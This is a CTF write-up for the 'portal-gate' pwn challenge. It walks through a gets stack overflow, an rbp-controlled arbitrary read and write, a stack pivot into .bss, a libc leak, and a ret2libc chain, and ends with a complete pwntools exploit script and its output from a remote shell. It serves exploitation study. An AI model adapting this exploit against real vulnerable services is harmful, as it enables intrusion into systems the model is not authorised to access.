---
title: portal-gate
date: 2026-11-30
category: pwn
event: N0v4CTF 2026
standfirst: >-
  A tiny non-PIE binary with a gets overflow, but no pop rdi anywhere and no win function. The intended primitive is not a gadget chain: two code blocks take their pointer from rbp, so controlling rbp gives arbitrary gets and printf calls.
summary: N0v4CTF 2026 · gets overflow, no pop rdi, rbp-controlled calls
solver: w6rst
files:
  - vuln
  - libc.so.6
  - ld-linux-x86-64.so.2
checksec:
  relro: Partial
  canary: false
  nx: true
  pie: false
  rpath: none
  runpath: none
  fortify: false
---

## 1. Initial Analysis

```text
vuln_patched: ELF 64-bit LSB executable, x86-64, dynamically linked,
              interpreter ./ld-linux-x86-64.so.2, not stripped
libc.so.6:    GNU C Library (Ubuntu GLIBC 2.39-0ubuntu8.12)
```

The binary ships its own loader and libc, and `RUNPATH` is `.`, so the remote
almost certainly uses those exact files.

## 2. Program Analysis

`main` only sets stdio buffering and calls `portal_gate`:

```c
void portal_gate(void) {
    char local_38[48];                 // rbp-0x30
    puts("Enter password to open the gate:");
    gets(local_38);
    printf("Password '%s' is incorrect!\n", local_38);
}
```

Disassembly of the interesting part:

```asm
4011a2  puts("Enter password to open the gate:")
4011b1  lea rax,[rbp-0x30]
4011b5  mov rdi,rax
4011bd  call gets                    <- unbounded write
4011c2  lea rax,[rbp-0x30]
4011c6  mov rsi,rax
4011c9  lea rax,"Password '%s' is incorrect!\n"
4011d0  mov rdi,rax
4011d8  call printf                  <- arbitrary read of rbp-0x30
4011de  leave
4011df  ret
```

Import list is only `puts`, `printf`, `gets`, `setvbuf`. There is no flag
function: the goal is a shell, so `system`/`execve` from the provided libc.

Two facts drive everything:

1. `leave` is `mov rsp,rbp; pop rbp`, so **every** `rbp` you control also
   moves the stack pointer.
2. Both the `gets` block (`0x4011b1`) and the `printf` block (`0x4011c2`)
   compute their argument as `rbp-0x30`.

So a controlled `rbp` is simultaneously a read address, a write address, and
a stack pivot.

Relevant globals:

```text
0x404000  puts@got        0x404018  setvbuf@got
0x404008  printf@got      0x404030  stdout  (copy relocation)
0x404010  gets@got        0x404040  stdin   (copy relocation)
```

## 3. Vulnerability Analysis

`gets(local_38)` writes without a bound into a 48-byte buffer:

```text
rbp-0x30  buffer
rbp+0x00  saved rbp        -> offset 0x30
rbp+0x08  return address   -> offset 0x38
```

No canary, so the saved `rbp` and return address are both attacker data.

The non-obvious primitive is the arbitrary read:

```text
return to 0x4011c2 with rbp = 0x404048
  -> rsi = 0x404048-0x30 = 0x404018 = setvbuf@got
  -> printf("%s", *(0x404018))  leaks a libc pointer
```

and the arbitrary write:

```text
return to 0x4011b1 with a chosen rbp
  -> rdi = rbp-0x30 -> gets() writes wherever we point it
```

The catch is the stack. `leave` sets `rsp = rbp`, so if `rbp = 0x404048`,
then `gets`/`printf` run with their stack inside `.bss`. Two consequences:

* The RELRO segment is page-aligned read-only at `0x403000-0x403fff`. A call
  entered with `rsp = 0x404048` pushes down into that page and dies. Measured
  crash: `SIGSEGV` at `_IO_new_file_underflow` with `rsp = 0x403fa8`.
* The first attempt wrote a pivot frame at `0x404030`; the `gets` NUL
  terminator landed on `0x404040`, which is the `stdin` **copy relocation**.
  Because the executable's copy preempts libc's `stdin`, every later `gets`
  dereferenced a corrupted `FILE*` and crashed. Any staged write must stay at
  or above `0x404048`.

## 4. Exploitation Strategy

1. Use the stack overflow to enter the `gets` block with `rbp = 0x404078`
   (`dest 0x404048`, real stack, because this block is entered straight from
   the original `leave`).
2. That `gets` writes a ladder into `.bss`. The ladder uses `pop rbp; ret`
   (`0x40117d`, an unaligned gadget inside `register_tm_clones`) to change
   `rbp` without moving `rsp`, and `leave; ret` with a high `rbp` to lift
   `rsp` into high `.bss`.
3. The leak block runs with `rbp = 0x404048` and `rsp = 0x404810`: printf
   reads `setvbuf@got` while its own stack stays in the writable page.
4. After the leak, the ladder lifts `rsp` to `0x404c10` and enters the `gets`
   block with `rbp = 0x404e00`, so the final chain is read into `.bss` above
   the stack.
5. That block's `leave` pivots to the chain:
   `ret; pop rdi; ret; "/bin/sh"; system`.

Alignment: the chain is entered at `0x404e08`; after `ret` -> `pop rdi` ->
`system`, `rsp = 0x404e28`, which is `8 mod 16`, so `system` gets a correctly
aligned stack.

## 5. Information Leaks

The leak is `setvbuf@got`, parsed as the six nonzero bytes between the two
literal parts of the format string:

```text
Password '<6 bytes>' is incorrect!
```

```python
libc.address = u64(raw.ljust(8, b"\x00")) - libc.sym["setvbuf"]
```

Validating `libc.address & 0xfff == 0` detects a truncated leak (an embedded
zero byte) or a libc mismatch. Against the live service the base was
`0x7f589aa5f000`, confirming the shipped libc:

```text
setvbuf  0x88550   ret       0x2882f
pop rdi  0x10f78b  system    0x58750
/bin/sh  0x1cb42f
```

## 6. Exploit Development

The ladder is one 3 KB `gets` payload. Offsets are relative to
`0x404048`:

```python
put(0x404048, 0x404c00); put(0x404050, leave_ret)  # leak leave -> high rsp
put(0x404078, 0x404800); put(0x404080, leave_ret)  # block1 leave -> high rsp
put(0x404800, 0x404048); put(0x404808, printf_block)
put(0x404c00, 0x404e00); put(0x404c08, gets_block)
```

Walk-through:

```asm
0x404078: pop rbp = 0x404800 ; ret = leave_ret
   leave: rsp = 0x404800, pop rbp = 0x404048, ret = printf_block
      leak printf with rbp = 0x404048, rsp = 0x404810
   leave: rsp = 0x404048, pop rbp = 0x404c00, ret = leave_ret
      leave: rsp = 0x404c00, pop rbp = 0x404e00, ret = gets_block
         final gets at 0x404dd0, rsp = 0x404c10
         leave -> chain at 0x404e08
```

The final chain must sit above the call stack (`0x404e00+`) so the `gets` and
`printf` frames do not overwrite it.

Three bugs found while developing this:

* Writing the pivot at `0x404030` corrupted the `stdin` copy relocation.
* Stack-pivoting `printf` into low `.bss` smashed it into the read-only
  RELRO page.
* `ROP(libc)` returns already-relocated gadget addresses once
  `libc.address` is set. Adding `libc.address` again produced a non-canonical
  address (`0xffffef90f78b`) and a silent `SIGSEGV`. Use
  `rop.find_gadget([...]).address` directly.

## 7. Final Exploit

```python title="exploit.py"
import sys
from pwn import *

def start(argv=[], *a, **kw):
    if args.GDB:
        return gdb.debug([exe] + argv, gdbscript=gdbscript, *a, **kw)
    elif args.REMOTE:
        return remote(sys.argv[1], int(sys.argv[2]), *a, **kw)
    return process([exe] + argv, *a, **kw)

gdbscript = '''
init-pwndbg
set follow-fork-mode parent
set follow-exec-mode same
continue
'''.format(**locals())

exe = './vuln_patched'
elf = context.binary = ELF(exe, checksec=False)
libc = ELF('./libc.so.6', checksec=False)
context.terminal = ['tmux', 'splitw', '-h']
context.log_level = 'info'

offset = 0x30
gets_block = 0x4011b1
printf_block = 0x4011c2
leave_ret = 0x4011de
stage = 0x404048
leak_rbp = 0x404048
final_rbp = 0x404e00

def build_stage():
    buf = bytearray(b'\x00' * (0x404c10 - stage))
    def put(addr, val):
        o = addr - stage
        buf[o:o + 8] = p64(val)
    put(0x404048, 0x404c00)
    put(0x404050, leave_ret)
    put(0x404078, 0x404800)
    put(0x404080, leave_ret)
    put(0x404800, leak_rbp)
    put(0x404808, printf_block)
    put(0x404c00, final_rbp)
    put(0x404c08, gets_block)
    return bytes(buf)

def attempt():
    global io
    io = start()
    io.recvuntil(b'gate:\n')
    p0 = flat(b'A' * offset, stage + 0x30, gets_block)
    io.send(p0 + b'\n' + build_stage() + b'\n')
    for _ in range(2):
        io.recvuntil(b"Password '")
        io.recvuntil(b"' is incorrect!\n")
    io.recvuntil(b"Password '")
    raw = io.recvuntil(b"' is incorrect!\n", drop=True)
    libc.address = u64(raw.ljust(8, b'\x00')) - libc.sym['setvbuf']
    if libc.address & 0xfff:
        io.close()
        return False
    log.success('libc = %#x' % libc.address)
    rop = ROP(libc)
    chain = flat(
        b'\x00' * offset,
        0,
        rop.find_gadget(['ret']).address,
        rop.find_gadget(['pop rdi', 'ret']).address,
        next(libc.search(b'/bin/sh')),
        libc.sym['system'],
    )
    if b'\n' in chain:
        io.close()
        return False
    io.send(chain + b'\n')
    io.recvuntil(b"Password '")
    io.recvuntil(b"' is incorrect!\n")
    sleep(0.3)
    io.sendline(b'cat flag.txt; cat /flag.txt; id')
    print(io.recvrepeat(2).decode(errors='replace'))
    io.interactive()
    return True

for _ in range(30):
    try:
        if attempt():
            break
    except EOFError:
        io.close()
```

```text
$ python3 exploit.py 34.87.191.188 9001 REMOTE
[+] libc = 0x7f589aa5f000
NVR{Re72LibC_1s_n0t_s0_E4syyyyy}
uid=1001(ctf) gid=1001(ctf) groups=1001(ctf)
```

## 8. Conclusion

The challenge hides its primitive in ordinary-looking code. There is no
`pop rdi`, but `lea rax,[rbp-0x30]` appears twice: once feeding `gets`, once
feeding `printf`. Control `rbp` and you have arbitrary read and write for
free.

The real difficulty is not the ROP chain but the stack. `leave` ties `rsp` to
`rbp`, so every useful pointer is also a stack pivot. Two environment details
decide whether it works:

* `0x403000-0x403fff` is read-only RELRO, so pivoted calls must run high in
  `.bss`.
* `0x404040` is the `stdin` copy relocation; writing there silently breaks
  every later `gets`.

Once the ladder keeps `rsp` at `0x404810` and the leak is parsed, the rest is
a textbook ret2libc with the shipped glibc 2.39.

## Related

- [[Stack Overflow Basics]]
- [[ret2win and ret2libc]]
- [[Libc Identification and Offsets]]
- [[Pwn-Index]]
